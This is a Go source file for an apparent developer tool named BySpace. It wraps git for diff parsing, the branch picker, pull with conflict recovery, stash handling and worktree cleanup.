// ListWorktrees parses `git worktree list --porcelain` for repoCwd.
func ListWorktrees(ctx context.Context, repoCwd string) ([]WorktreeEntry, error) {
	out, err := runGit(ctx, repoCwd, "worktree", "list", "--porcelain")
	if err != nil {
		return []WorktreeEntry{}, err
	}
	var list []WorktreeEntry
	var cur WorktreeEntry
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			if cur.WorktreePath != "" {
				list = append(list, cur)
				cur = WorktreeEntry{}
			}
			continue
		}
		if p, ok := strings.CutPrefix(line, "worktree "); ok {
			cur.WorktreePath = p
		} else if h, ok := strings.CutPrefix(line, "HEAD "); ok {
			cur.HeadSha = h
		} else if b, ok := strings.CutPrefix(line, "branch refs/heads/"); ok {
			cur.Branch = b
		}
	}
	if cur.WorktreePath != "" {
		list = append(list, cur)
	}
	if list == nil {
		list = []WorktreeEntry{}
	}
	return list, nil
}

var hunkHeaderRe = regexp.MustCompile(`^@@ -(\d+)(?:,(\d+))? \+(\d+)(?:,(\d+))? @@`)

// ParseUnifiedDiff parses a git unified diff output into structured ParsedDiffFile entries with hunks and lines.
//
// A rename is reported by git as a header-only section (`rename from` / `rename to`) with no hunks, and
// `extractDiffFilePath` returns the NEW path. That is why the caller gets `OldPath` filled in: without it
// the client cannot revert the rename, and the header counted 0 added lines for a file that is entirely
// new content under its new name.
func ParseUnifiedDiff(diffText string) []ParsedDiffFile {
	if strings.TrimSpace(diffText) == "" {
		return []ParsedDiffFile{}
	}
	rawSections := strings.Split("\n"+diffText, "\ndiff --git ")
	files := make([]ParsedDiffFile, 0, len(rawSections))

	for _, sec := range rawSections[1:] {
		lines := strings.Split(sec, "\n")
		if len(lines) == 0 {
			continue
		}
		isNew := strings.Contains(sec, "\nnew file mode") || strings.Contains(sec, "\n--- /dev/null")
		isDeleted := strings.Contains(sec, "\ndeleted file mode") || strings.Contains(sec, "\n+++ /dev/null")
		filePath := extractDiffFilePath(lines)
		oldPath := extractRenameSource(lines)

		hunks := make([]DiffHunk, 0)
		var curHunk *DiffHunk
		additions := 0
		deletions := 0

		for _, line := range lines[1:] {
			if strings.HasPrefix(line, "index ") ||
				strings.HasPrefix(line, "--- ") ||
				strings.HasPrefix(line, "+++ ") ||
				strings.HasPrefix(line, "new file mode") ||
				strings.HasPrefix(line, "deleted file mode") {
				continue
			}
			if m := hunkHeaderRe.FindStringSubmatch(line); m != nil {
				if curHunk != nil {
					hunks = append(hunks, *curHunk)
				}
				oldStart, _ := strconv.Atoi(m[1])
				oldCount := 1
				if m[2] != "" {
					oldCount, _ = strconv.Atoi(m[2])
				}
				newStart, _ := strconv.Atoi(m[3])
				newCount := 1
				if m[4] != "" {
					newCount, _ = strconv.Atoi(m[4])
				}
				curHunk = &DiffHunk{
					OldStart: oldStart,
					OldCount: oldCount,
					NewStart: newStart,
					NewCount: newCount,
					Lines: []DiffLine{
						{Type: "header", Content: m[0]},
					},
				}
				continue
			}
			if curHunk == nil {
				continue
			}
			if strings.HasPrefix(line, "+") {
				curHunk.Lines = append(curHunk.Lines, DiffLine{Type: "add", Content: clampDiffLine(line[1:])})
				additions++
			} else if strings.HasPrefix(line, "-") {
				curHunk.Lines = append(curHunk.Lines, DiffLine{Type: "remove", Content: clampDiffLine(line[1:])})
				deletions++
			} else if strings.HasPrefix(line, " ") {
				curHunk.Lines = append(curHunk.Lines, DiffLine{Type: "context", Content: clampDiffLine(line[1:])})
			}
		}
		if curHunk != nil {
			hunks = append(hunks, *curHunk)
		}

		files = append(files, ParsedDiffFile{
			Path:      filePath,
			OldPath:   oldPath,
			IsNew:     isNew,
			IsDeleted: isDeleted,
			Additions: additions,
			Deletions: deletions,
			Hunks:     hunks,
			Status:    "ok",
		})
	}
	return files
}

// extractRenameSource reads the source path out of a `rename from` / `copy from` header line.
//
// Git reports a rename as a header-only section with no hunks, so a caller that only looks at the
// patch body sees an empty file and reports zero changed lines.
func extractRenameSource(lines []string) string {
	for _, line := range lines {
		if after, ok := strings.CutPrefix(line, "rename from "); ok {
			return strings.TrimSpace(after)
		}
		if after, ok := strings.CutPrefix(line, "copy from "); ok {
			return strings.TrimSpace(after)
		}
	}
	return ""
}

func extractDiffFilePath(lines []string) string {
	first := lines[0]
	if idx := strings.Index(first, " b/"); idx != -1 && strings.HasPrefix(first, "a/") {
		return first[idx+3:]
	}
	for _, l := range lines {
		if after, ok := strings.CutPrefix(l, "+++ b/"); ok {
			return strings.TrimSpace(after)
		}
		if after, ok := strings.CutPrefix(l, "--- a/"); ok {
			return strings.TrimSpace(after)
		}
	}
	parts := strings.Fields(first)
	if len(parts) >= 2 {
		return strings.TrimPrefix(parts[len(parts)-1], "b/")
	}
	return "unknown"
}

// gitPatch keeps the parser's context markers and path prefixes independent
// of repository presentation settings. Neither diff drivers nor text conversion
// commands should run when a pane opens or metadata is generated.
func gitPatch(ctx context.Context, cwd, command string, extra ...string) (string, error) {
	args := []string{"-c", "diff.suppressBlankEmpty=false", command,
		"--no-ext-diff", "--no-textconv", "--no-color", "--src-prefix=a/", "--dst-prefix=b/"}
	out, err := GitRawOutput(ctx, cwd, append(args, extra...)...)
	// A trailing space can be the entire last context line.
	return strings.TrimSuffix(out, "\n"), err
}

// GitDiff runs the same comparison for initial and live views.
func GitDiff(ctx context.Context, cwd string, ignoreWhitespace bool, extra ...string) (string, error) {
	if ignoreWhitespace {
		extra = append([]string{"-w"}, extra...)
	}
	return gitPatch(ctx, cwd, "diff", extra...)
}

// GetWorkingDiff computes modified and untracked files with full unified diff hunks against HEAD.
func GetWorkingDiff(ctx context.Context, cwd string, ignoreWhitespace bool) ([]ParsedDiffFile, error) {
	patch, err := GitDiff(ctx, cwd, ignoreWhitespace, "HEAD")
	if err != nil {
		patch, _ = GitDiff(ctx, cwd, ignoreWhitespace)
	}
	files := ParseUnifiedDiff(patch)

	// A rename arrives as a header-only section, so the patch body is empty and the counted lines are
	// zero. Diffing the new path on its own makes git report it as a new file, which is what the node
	// daemon showed: the file's whole content as added lines, plus the source path to revert it.
	for i := range files {
		if files[i].OldPath == "" || len(files[i].Hunks) > 0 {
			continue
		}
		perPath, perPathErr := GitDiff(ctx, cwd, ignoreWhitespace, "HEAD", "--", files[i].Path)
		if perPathErr != nil {
			continue
		}
		parsed := ParseUnifiedDiff(perPath)
		if len(parsed) == 0 {
			continue
		}
		files[i].Additions = parsed[0].Additions
		files[i].Deletions = parsed[0].Deletions
		files[i].Hunks = parsed[0].Hunks
	}

	seen := make(map[string]bool, len(files))
	for _, f := range files {
		seen[f.Path] = true
		if f.OldPath != "" {
			seen[f.OldPath] = true
		}
	}

	untrackedOut, err := runGit(ctx, cwd, "ls-files", "--others", "--exclude-standard")
	if err == nil && untrackedOut != "" {
		for _, rel := range strings.Split(untrackedOut, "\n") {
			rel = strings.TrimSpace(rel)
			if rel == "" || seen[rel] {
				continue
			}
			absPath := filepath.Join(cwd, rel)
			raw, readErr := os.ReadFile(absPath)
			if readErr != nil || len(raw) > 256*1024 || bytes.IndexByte(raw, 0) != -1 {
				continue
			}
			contentLines := strings.Split(strings.TrimSuffix(string(raw), "\n"), "\n")
			diffLines := make([]DiffLine, 0, len(contentLines)+1)
			diffLines = append(diffLines, DiffLine{
				Type:    "header",
				Content: "@@ -0,0 +1," + strconv.Itoa(len(contentLines)) + " @@",
			})
			for _, cl := range contentLines {
				diffLines = append(diffLines, DiffLine{Type: "add", Content: cl})
			}
			files = append(files, ParsedDiffFile{
				Path:      rel,
				IsNew:     true,
				Additions: len(contentLines),
				Deletions: 0,
				Hunks: []DiffHunk{
					{
						OldStart: 0,
						OldCount: 0,
						NewStart: 1,
						NewCount: len(contentLines),
						Lines:    diffLines,
					},
				},
				Status: "ok",
			})
		}
	}
	if files == nil {
		files = []ParsedDiffFile{}
	}
	return files, nil
}

// GetCommitFileDiff returns the parsed unified diff for a single file in a specific commit.
func GetCommitFileDiff(ctx context.Context, cwd, sha, relPath string) (*ParsedDiffFile, error) {
	patch, err := gitPatch(ctx, cwd, "show", "--root", "--format=", "--end-of-options", sha, "--", ":(literal)"+relPath)
	if err != nil || strings.TrimSpace(patch) == "" {
		return nil, err
	}
	parsed := ParseUnifiedDiff(patch)
	if len(parsed) == 0 {
		return nil, nil
	}
	return &parsed[0], nil
}

// CommitAll stages all changes and commits them with the given message.
func CommitAll(ctx context.Context, cwd, message string) error {
	if _, err := runGit(ctx, cwd, "add", "-A"); err != nil {
		return err
	}
	_, err := runGit(ctx, cwd, "commit", "-m", message)
	return err
}

// DiscardChanges resets tracked modifications and removes untracked files.
func DiscardChanges(ctx context.Context, cwd string) error {
	if _, err := runGit(ctx, cwd, "reset", "--hard", "HEAD"); err != nil {
		return err
	}
	_, err := runGit(ctx, cwd, "clean", "-fd")
	return err
}

// RenameBranch renames the current branch to newName.
func RenameBranch(ctx context.Context, cwd, newName string) (string, error) {
	if err := ValidateBranchName(ctx, cwd, newName); err != nil {
		return "", err
	}
	if _, err := runGit(ctx, cwd, "branch", "-m", newName); err != nil {
		return "", err
	}
	cur, _ := runGit(ctx, cwd, "rev-parse", "--abbrev-ref", "HEAD")
	return cur, nil
}

// ValidateBranch checks only branch refs, never tags, paths or revision expressions.
func ValidateBranch(ctx context.Context, cwd, refName string) (bool, string, bool) {
	ref, err := ResolveBranchRef(ctx, cwd, refName)
	return err == nil, ref.SHA, strings.HasPrefix(ref.Ref, "refs/remotes/")
}

// ListBranches returns local branch names for cwd.
func ListBranches(ctx context.Context, cwd string) []string {
	branches := make([]string, 0, 32)
	for name := range localBranchOIDs(ctx, cwd) {
		branches = append(branches, name)
	}
	// Remote-only branches belong in the list: a picker that hides them cannot check out a branch a
	// teammate pushed, which is the main reason to open it on a fresh clone.
	for name := range remoteBranchOIDs(ctx, cwd) {
		if _, hasLocal := localBranchOIDs(ctx, cwd)[name]; hasLocal {
			continue
		}
		branches = append(branches, name)
	}
	sort.Strings(branches)
	return branches
}

// gitRef is one ref with the date the picker sorts by.
type gitRef struct {
	Name          string
	CommitterDate int64
	OID           string
}

// listGitRefs reads name/committerdate/oid for a ref prefix.
//
// Sorted by author date in git's own order? No: sorted here by committer date descending, which is what makes the
// picker show recently used branches first. `--sort=-committerdate` would do it in git, but the same three fields are
// read twice (local and remote) and mixing sorted output with map insertion would be harder to reason about.
func listGitRefs(ctx context.Context, cwd, prefix string) []gitRef {
	out, err := runGit(ctx, cwd, "for-each-ref", "--format=%(refname)\t%(committerdate:unix)\t%(objectname)", prefix)
	if err != nil || strings.TrimSpace(out) == "" {
		return nil
	}
	refs := make([]gitRef, 0, 32)
	for _, line := range strings.Split(out, "\n") {
		fields := strings.Split(strings.TrimSpace(line), "\t")
		if len(fields) != 3 || fields[0] == "" || fields[2] == "" {
			continue
		}
		date := int64(0)
		if parsed, convErr := strconv.ParseInt(fields[1], 10, 64); convErr == nil {
			date = parsed
		}
		refs = append(refs, gitRef{Name: fields[0], CommitterDate: date, OID: fields[2]})
	}
	return refs
}

// localBranchOIDs maps a short local branch name to its oid.
func localBranchOIDs(ctx context.Context, cwd string) map[string]string {
	out := make(map[string]string, 16)
	for _, ref := range listGitRefs(ctx, cwd, "refs/heads") {
		if name := normalizeBranchSuggestionName(ref.Name); name != "" {
			out[name] = ref.OID
		}
	}
	return out
}

// remoteBranchOIDs maps a short branch name to its origin oid.
//
// Only `origin`: a second remote would produce two entries for the same name with no way to tell them apart in the
// picker, and origin is the one BySpace pushes to.
func remoteBranchOIDs(ctx context.Context, cwd string) map[string]string {
	out := make(map[string]string, 16)
	for _, ref := range listGitRefs(ctx, cwd, "refs/remotes/origin") {
		if name := normalizeBranchSuggestionName(ref.Name); name != "" {
			out[name] = ref.OID
		}
	}
	return out
}

// normalizeBranchSuggestionName strips the ref prefixes a picker does not show.
//
// Returns "" for entries that are not branch names: `HEAD` and a bare `origin` are ref bookkeeping, and listing them
// as branches offers a checkout that would fail.
func normalizeBranchSuggestionName(raw string) string {
	name, local := strings.CutPrefix(raw, "refs/heads/")
	if !local {
		name = strings.TrimPrefix(raw, "refs/remotes/origin/")
	}
	if name == "" || name == "HEAD" || name == "origin" {
		return ""
	}
	return name
}

// BranchSuggestion is one row in the branch picker.
type BranchSuggestion struct {
	Name          string `json:"name"`
	HasLocal      bool   `json:"hasLocal"`
	HasRemote     bool   `json:"hasRemote"`
	CommitterDate int64  `json:"committerDate"`
	LocalAhead    *int   `json:"localAhead,omitempty"`
	LocalBehind   *int   `json:"localBehind,omitempty"`
}

// ListBranchSuggestions lists branches with where they exist and how far apart the two sides are.
//
// Ported from listBranchSuggestions. The picker labels a row "Local", "Remote" or "Local • Remote" from
// hasLocal/hasRemote; Go sent neither, so every row looked local-only and a branch that existed only on origin could
// not be seen at all — it was not in the list.
func ListBranchSuggestions(ctx context.Context, cwd, query string, limit int) []BranchSuggestion {
	if limit <= 0 {
		limit = 50
	}
	if limit > 200 {
		limit = 200
	}
	normalizedQuery := strings.ToLower(strings.TrimSpace(query))

	local := localBranchOIDs(ctx, cwd)
	remote := remoteBranchOIDs(ctx, cwd)

	names := make([]string, 0, len(local)+len(remote))
	seen := make(map[string]bool, len(local)+len(remote))
	for name := range local {
		if !seen[name] {
			seen[name] = true
			names = append(names, name)
		}
	}
	for name := range remote {
		if !seen[name] {
			seen[name] = true
			names = append(names, name)
		}
	}

	if normalizedQuery != "" {
		filtered := names[:0]
		for _, name := range names {
			if strings.Contains(strings.ToLower(name), normalizedQuery) {
				filtered = append(filtered, name)
			}
		}
		names = filtered
	}

	// Prefix matches first, then most recent committer date, then name — the order a person scanning a list expects.
	dates := make(map[string]int64, len(names))
	for _, ref := range listGitRefs(ctx, cwd, "refs/heads") {
		if name := normalizeBranchSuggestionName(ref.Name); name != "" {
			dates[name] = maxInt64(dates[name], ref.CommitterDate)
		}
	}
	for _, ref := range listGitRefs(ctx, cwd, "refs/remotes/origin") {
		if name := normalizeBranchSuggestionName(ref.Name); name != "" {
			dates[name] = maxInt64(dates[name], ref.CommitterDate)
		}
	}
	sort.SliceStable(names, func(i, j int) bool {
		left, right := names[i], names[j]
		if normalizedQuery != "" {
			leftPrefix := strings.HasPrefix(strings.ToLower(left), normalizedQuery)
			rightPrefix := strings.HasPrefix(strings.ToLower(right), normalizedQuery)
			if leftPrefix != rightPrefix {
				return leftPrefix
			}
		}
		if dates[left] != dates[right] {
			return dates[left] > dates[right]
		}
		return left < right
	})
	if len(names) > limit {
		names = names[:limit]
	}

	suggestions := make([]BranchSuggestion, 0, len(names))
	for _, name := range names {
		localOID, hasLocal := local[name]
		remoteOID, hasRemote := remote[name]
		suggestion := BranchSuggestion{
			Name:      name,
			HasLocal:  hasLocal,
			HasRemote: hasRemote,
		}
		suggestion.CommitterDate = dates[name]
		// Ahead/behind only means something when both sides exist. Identical oids are 0/0 without asking git.
		if hasLocal && hasRemote {
			if localOID == remoteOID {
				zero := 0
				suggestion.LocalAhead = &zero
				zeroAgain := 0
				suggestion.LocalBehind = &zeroAgain
			} else if ahead, behind, ok := branchAheadBehind(ctx, cwd, name); ok {
				suggestion.LocalAhead = &ahead
				suggestion.LocalBehind = &behind
			}
		}
		suggestions = append(suggestions, suggestion)
	}
	return suggestions
}

// branchAheadBehind counts the commits the two sides differ by.
//
// Reported as unknown on failure rather than 0/0: a divergence the daemon could not measure must not read as "in sync".
func branchAheadBehind(ctx context.Context, cwd, name string) (int, int, bool) {
	out, err := runGit(ctx, cwd, "rev-list", "--left-right", "--count",
		"refs/heads/"+name+"...refs/remotes/origin/"+name)
	if err != nil {
		return 0, 0, false
	}
	fields := strings.Fields(out)
	if len(fields) != 2 {
		return 0, 0, false
	}
	ahead, aheadErr := strconv.Atoi(fields[0])
	behind, behindErr := strconv.Atoi(fields[1])
	if aheadErr != nil || behindErr != nil {
		return 0, 0, false
	}
	return ahead, behind, true
}

// maxInt64 returns the larger value.
func maxInt64(left, right int64) int64 {
	if left > right {
		return left
	}
	return right
}

// A rebase can itself be replaying a merge. Check the enclosing operation first.
func pullOperation(dir string) (string, error) {
	for _, marker := range []struct{ path, operation string }{
		{"rebase-merge", "rebase"},
		{"rebase-apply/applying", "git am"},
		{"rebase-apply", "rebase"},
		{"MERGE_HEAD", "merge"},
	} {
		_, err := os.Lstat(filepath.Join(dir, marker.path))
		if err == nil {
			return marker.operation, nil
		}
		if !errors.Is(err, os.ErrNotExist) {
			return "", err
		}
	}
	return "", nil
}

// Git allows Unicode whitespace in ref names. Only remove the record terminator.
func trimPullLineEnding(value string) string {
	if line, ok := strings.CutSuffix(value, "\r\n"); ok {
		return line
	}
	return strings.TrimSuffix(value, "\n")
}

// Pull runs inside the caller's repository mutation gate.
func Pull(ctx context.Context, cwd string) error {
	dir, _, err := ResolveGitDirs(ctx, cwd)
	if err != nil {
		return err
	}
	pending, err := pullOperation(dir)
	if err != nil {
		return err
	}
	if pending != "" {
		return fmt.Errorf("Finish or abort the current %s before pulling.", pending)
	}
	branch, err := GitRawOutput(ctx, cwd, "symbolic-ref", "--quiet", "HEAD")
	if err != nil {
		return fmt.Errorf("Cannot pull without a current branch: %w", err)
	}
	branch = trimPullLineEnding(branch)
	// An unborn branch can receive its first commit, but has no abort target.
	head, err := runGit(ctx, cwd, "rev-parse", "--revs-only", "HEAD")
	if err != nil {
		return err
	}
	// Keep Trace2 data private and scoped to this invocation.
	file, err := os.CreateTemp("", "byspace-pull-*")
	if err != nil {
		return err
	}
	attempt := pullAttempt{dir: dir, branch: branch, head: head, trace: file.Name()}
	defer func() {
		if err := os.Remove(attempt.trace); err != nil {
			slog.Warn("could not remove Git pull trace", "error", err)
		}
	}()
	if err := file.Close(); err != nil {
		return err
	}
	_, err = runGitAttempt(ctx, cwd, "", true, &attempt, "pull", "--no-edit")
	if err == nil {
		return nil
	}

	// Cancellation can arrive after Git has written the conflict. Keep the gate
	// through bounded recovery, even if the requesting session has gone away.
	recovery, cancel := context.WithTimeout(context.WithoutCancel(ctx), gitMutationTimeout)
	defer cancel()
	operation, checkErr := pullOperation(dir)
	if checkErr != nil {
		return fmt.Errorf("%w (cannot check pull state: %v)", err, checkErr)
	}
	if operation == "" {
		return err
	}
	current, _, checkErr := ResolveGitDirs(recovery, cwd)
	if checkErr != nil {
		return fmt.Errorf("%w (cannot identify checkout: %v)", err, checkErr)
	}
	owned, checkErr := attempt.ownsOperation(operation)
	if checkErr != nil {
		return fmt.Errorf("%w (cannot verify %s: %v)", err, operation, checkErr)
	}
	if current != dir || !owned {
		return fmt.Errorf("%w. Inspect the current %s before retrying", err, operation)
	}
	if checkErr := attempt.verifyPullState(recovery, cwd); checkErr != nil {
		return fmt.Errorf("Left the %s in progress because %v. Run git status and review your changes before continuing or aborting. Pull failed: %w", operation, checkErr, err)
	}
	if _, abortErr := runPullRecoveryGit(recovery, cwd, operation, "--abort"); abortErr != nil {
		return fmt.Errorf("Could not abort %s: %v. Run git status and review your changes. Pull failed: %w", operation, abortErr, err)
	}
	return fmt.Errorf("Pull failed. Aborted the %s. Check the cause before retrying: %w", operation, err)
}

// Do not wait for scheduler capacity between checks or before abort.
// Another process can still write between verification and Git taking its locks.
func runPullRecoveryGit(ctx context.Context, cwd string, args ...string) (string, error) {
	release, ok := tryAcquireGitSlot()
	if !ok {
		return "", errors.New("Git scheduler is busy")
	}
	defer release()
	cctx, cancel := context.WithTimeout(ctx, gitCommandTimeout(args))
	defer cancel()
	return runGitInSlot(cctx, cwd, "", false, nil, args...)
}

// The mutation gate cannot stop an external client from editing or staging
// files during pull. Compare both copies with the tree Git recorded before
// running hooks. Unmerged index stages are expected, but their working files
// must still match Git's original conflict output.
func (p pullAttempt) verifyPullState(ctx context.Context, cwd string) error {
	tree, err := runPullRecoveryGit(ctx, cwd, "rev-parse", "--verify", "AUTO_MERGE^{tree}")
	if err != nil {
		return fmt.Errorf("Git's automatic merge result is unavailable: %w", err)
	}
	tree = strings.TrimSpace(tree)
	staged, err := runPullRecoveryGit(ctx, cwd, "diff", "--cached", "--diff-filter=u", "--name-only", "-z", tree, "--")
	if err != nil {
		return fmt.Errorf("could not verify the index: %w", err)
	}
	if staged != "" {
		return errors.New("staged changes differ from Git's automatic merge")
	}
	working, err := runPullRecoveryGit(ctx, cwd, "diff", "--name-only", "-z", tree, "--")
	if err != nil {
		return fmt.Errorf("could not verify working files: %w", err)
	}
	if working != "" {
		return errors.New("working files differ from Git's automatic merge")
	}
	// Rebase detaches HEAD. Its orig-head file cannot tell us whether
	// another client has since moved the branch that abort would restore.
	tip, err := runPullRecoveryGit(ctx, cwd, "show-ref", "--verify", "--hash", p.branch)
	if err != nil {
		return fmt.Errorf("could not verify the original branch: %w", err)
	}
	if strings.TrimSpace(tip) != p.head {
		return errors.New("the original branch moved during pull")
	}
	return nil
}

type pullAttempt struct {
	dir, branch, head string
	trace             string
	conflict          bool
}

// Git prints conflicts on stdout, but a rejected merge commit only produces
// stderr, which can also contain arbitrary remote messages. Git's Trace2 events
// distinguish a hook in pull's merge from a nested command during fetch.
func (p pullAttempt) mergeHookFailed() (bool, error) {
	file, err := os.Open(p.trace)
	if err != nil {
		return false, err
	}
	defer file.Close()
	var mergeSID string
	hookID := -1
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		var event struct {
			Event, SID, Hierarchy string
			Hook                  string `json:"hook_name"`
			ChildID               int    `json:"child_id"`
			Code                  int
		}
		if err := json.Unmarshal(scanner.Bytes(), &event); err != nil {
			return false, err
		}
		if event.Event == "cmd_name" && event.Hierarchy == "pull/merge" {
			mergeSID = event.SID
		}
		if mergeSID == "" || event.SID != mergeSID {
			continue
		}
		hookFailed := event.Event == "child_exit" && event.ChildID == hookID && event.Code != 0
		if hookFailed {
			return true, nil
		}
		if event.Event != "child_start" {
			continue
		}
		switch event.Hook {
		case "pre-merge-commit", "prepare-commit-msg", "commit-msg":
			hookID = event.ChildID
		}
	}
	return false, scanner.Err()
}

func (p pullAttempt) ownsOperation(operation string) (bool, error) {
	if p.head == "" {
		return false, nil
	}
	if operation != "merge" && operation != "rebase" {
		return false, nil
	}
	if !p.conflict {
		if operation != "merge" {
			return false, nil
		}
		failed, err := p.mergeHookFailed()
		if err != nil || !failed {
			return false, err
		}
	}
	read := func(path string) (string, error) {
		data, err := os.ReadFile(filepath.Join(p.dir, path))
		if err != nil {
			return "", err
		}
		return trimPullLineEnding(string(data)), nil
	}
	fetch, err := read("FETCH_HEAD")
	if err != nil {
		return false, err
	}
	incoming, rest, ok := strings.Cut(fetch, "\t")
	validMergeCandidate := ok && incoming != "" && strings.HasPrefix(rest, "\t")
	if !validMergeCandidate {
		return false, nil
	}
	expected := map[string]string{"HEAD": "ref: " + p.branch, "ORIG_HEAD": p.head, "MERGE_HEAD": incoming}
	if operation == "rebase" {
		backend := "rebase-merge/"
		if _, err := os.Lstat(filepath.Join(p.dir, backend)); errors.Is(err, os.ErrNotExist) {
			backend = "rebase-apply/"
		} else if err != nil {
			return false, err
		}
		expected = map[string]string{backend + "head-name": p.branch, backend + "orig-head": p.head, backend + "onto": incoming}
	}
	for path, want := range expected {
		got, err := read(path)
		if err != nil {
			return false, err
		}
		if got != want {
			return false, nil
		}
	}
	return true, nil
}

// Merge runs `git merge <ref>`.
func Merge(ctx context.Context, cwd, ref string) error {
	if err := AssertSafeGitRef(ref, "merge ref"); err != nil {
		return err
	}
	if strings.TrimSpace(ref) == "" {
		ref = "main"
	}
	_, err := runGit(ctx, cwd, "merge", "--no-edit", ref)
	return err
}

type StashEntry struct {
	Index     int     `json:"index"`
	Message   string  `json:"message"`
	Branch    *string `json:"branch"`
	IsBySpace bool    `json:"isBySpace"`
}

// BySpaceAutoStashPrefix identifies stashes created by the branch switcher.
const BySpaceAutoStashPrefix = "byspace-auto-stash: "

// StashList returns git stash entries.
func StashList(ctx context.Context, cwd string) ([]StashEntry, error) {
	out, err := runGit(ctx, cwd, "stash", "list", "--format=%gd\x1f%gs")
	if err != nil || out == "" {
		return []StashEntry{}, err
	}
	lines := strings.Split(out, "\n")
	entries := make([]StashEntry, 0, len(lines))
	for idx, line := range lines {
		parts := strings.SplitN(line, "\x1f", 2)
		msg := line
		if len(parts) == 2 {
			msg = parts[1]
		}
		_, label, _ := strings.Cut(msg, ": ")
		branch, tagged := strings.CutPrefix(label, BySpaceAutoStashPrefix)
		entry := StashEntry{
			Index:     idx,
			Message:   msg,
			IsBySpace: tagged || strings.Contains(msg, "byspace"),
		}
		if tagged && branch != "" {
			entry.Branch = &branch
		}
		entries = append(entries, entry)
	}
	return entries, nil
}

// StashSave runs `git stash push -u -m <message>`.
func StashSave(ctx context.Context, cwd, message string) error {
	if strings.TrimSpace(message) == "" {
		message = "byspace stash"
	}
	_, err := runGit(ctx, cwd, "stash", "push", "-u", "-m", message)
	return err
}

var (
	ErrStashPopConflict = errors.New("stash pop conflicted")
	ErrStashPopRefused  = errors.New("stash pop refused")
)

// StashPopIndex pops a specific stash entry; index 0 = latest.
func StashPopIndex(ctx context.Context, cwd string, index int) error {
	args := []string{"stash", "pop"}
	if index > 0 {
		args = append(args, "stash@{"+strconv.Itoa(index)+"}")
	}
	_, err := runGit(ctx, cwd, args...)
	var failure *gitCommandError
	var exit *exec.ExitError
	if !errors.As(err, &failure) || !errors.As(err, &exit) {
		return err
	}

	// Git reports merge conflicts on stdout. A refusal to overwrite local changes
	// or to pop onto an already unmerged index is a different outcome.
	if exit.ExitCode() == 1 {
		for line := range strings.SplitSeq(failure.stdout, "\n") {
			if strings.HasPrefix(line, "CONFLICT (") {
				return ErrStashPopConflict
			}
		}
	}
	if strings.Contains(failure.stderr, "would be overwritten") || strings.Contains(failure.stdout, ": needs merge") {
		return ErrStashPopRefused
	}
	return err
}

// CommitWithOptions commits staged changes, optionally staging everything first.
func CommitWithOptions(ctx context.Context, cwd, message string, addAll bool) error {
	if addAll {
		if _, err := runGit(ctx, cwd, "add", "-A"); err != nil {
			return err
		}
	}
	_, err := runGit(ctx, cwd, "commit", "-m", message)
	return err
}

// RemoveWorktreeFromDisk runs `git worktree remove --force <path>` against the owning repo.
func RemoveWorktreeFromDisk(ctx context.Context, worktreePath string) error {
	if strings.TrimSpace(worktreePath) == "" {
		return nil
	}
	parent := filepath.Dir(filepath.Clean(worktreePath))
	for dir := parent; ; {
		if _, err := os.Stat(filepath.Join(dir, ".git")); err == nil {
			_, rmErr := runGit(ctx, dir, "worktree", "remove", "--force", worktreePath)
			return rmErr
		}
		next := filepath.Dir(dir)
		if next == dir || next == "." {
			break
		}
		dir = next
	}
	return os.RemoveAll(worktreePath)
}

// DeleteOwnedWorktree removes a BySpace-owned worktree directory from disk.
//
// The repository is named explicitly rather than discovered by walking up from the worktree: a
// BySpace worktree lives at <home>/worktrees/<repo-hash>/<slug>, so nothing above it holds a
// `.git`, and walking up would fall through to a plain RemoveAll that leaves the repository's
// worktree admin directory behind. `worktree prune` then forgets the entry, so a later
// `create` can reuse the branch.
//
// A directory that is already gone counts as success: the caller asked for it to be absent.
func DeleteOwnedWorktree(ctx context.Context, repoRoot, worktreePath string) error {
	return DeleteOwnedWorktreeWithGuard(ctx, repoRoot, worktreePath, nil)
}

func worktreeRemovalDelays() []time.Duration {
	return []time.Duration{0, 100 * time.Millisecond, 300 * time.Millisecond, 700 * time.Millisecond, 1500 * time.Millisecond}
}

// DeleteOwnedWorktreeWithGuard rechecks guard before every destructive Git or filesystem operation.
// Confirmed force archive uses it to stop if the path leaves BySpace ownership or gains an active workspace.
func DeleteOwnedWorktreeWithGuard(ctx context.Context, repoRoot, worktreePath string, guard func() error) error {
	return deleteOwnedWorktreeGuarded(ctx, repoRoot, worktreePath, os.RemoveAll, worktreeRemovalDelays(), guard)
}

func deleteOwnedWorktree(ctx context.Context, repoRoot, worktreePath string, removeAll func(string) error, delays []time.Duration) error {
	return deleteOwnedWorktreeGuarded(ctx, repoRoot, worktreePath, removeAll, delays, nil)
}

func deleteOwnedWorktreeGuarded(ctx context.Context, repoRoot, worktreePath string, removeAll func(string) error, delays []time.Duration, guard func() error) error {
	if strings.TrimSpace(worktreePath) == "" {
		return nil
	}
	check := func() error {
		if guard != nil {
			return guard()
		}
		return nil
	}
	if err := check(); err != nil {
		return err
	}
	prune := func() error {
		if err := check(); err != nil {
			return err
		}
		if strings.TrimSpace(repoRoot) != "" {
			_, _ = runGit(ctx, repoRoot, "worktree", "prune")
		}
		return nil
	}
	if pathAbsent(worktreePath) {
		return prune()
	}
	if strings.TrimSpace(repoRoot) != "" {
		if err := check(); err != nil {
			return err
		}
		if _, err := runGit(ctx, repoRoot, "worktree", "remove", "--force", "--force", worktreePath); err == nil && pathAbsent(worktreePath) {
			return prune()
		}
	}

	var lastErr error
	for attempt, delay := range delays {
		if delay > 0 {
			timer := time.NewTimer(delay)
			select {
			case <-ctx.Done():
				if !timer.Stop() {
					<-timer.C
				}
				return ctx.Err()
			case <-timer.C:
			}
		}
		if err := check(); err != nil {
			return err
		}
		removeErr := removeAll(worktreePath)
		if pathAbsent(worktreePath) {
			return prune()
		}
		lastErr = removeErr
		if lastErr == nil {
			lastErr = fmt.Errorf("directory still exists")
		}
		if attempt == len(delays)-1 {
			return fmt.Errorf("remove worktree %s after %d attempts: %w", worktreePath, len(delays), lastErr)
		}
	}
	return nil
}

func pathAbsent(path string) bool {
	_, err := os.Lstat(path)
	return os.IsNotExist(err)
}

// PruneWorktrees drops worktree admin entries whose directory no longer exists.
//
// An interrupted archive (or a directory the user deleted by hand) leaves `git worktree`
// believing the path is still checked out, which makes the next `worktree add` for that branch
// or path fail. Pruning is idempotent and harmless when there is nothing stale.
func PruneWorktrees(ctx context.Context, repoRoot string) error {
	if strings.TrimSpace(repoRoot) == "" {
		return nil
	}
	_, err := runGit(ctx, repoRoot, "worktree", "prune")
	return err
}

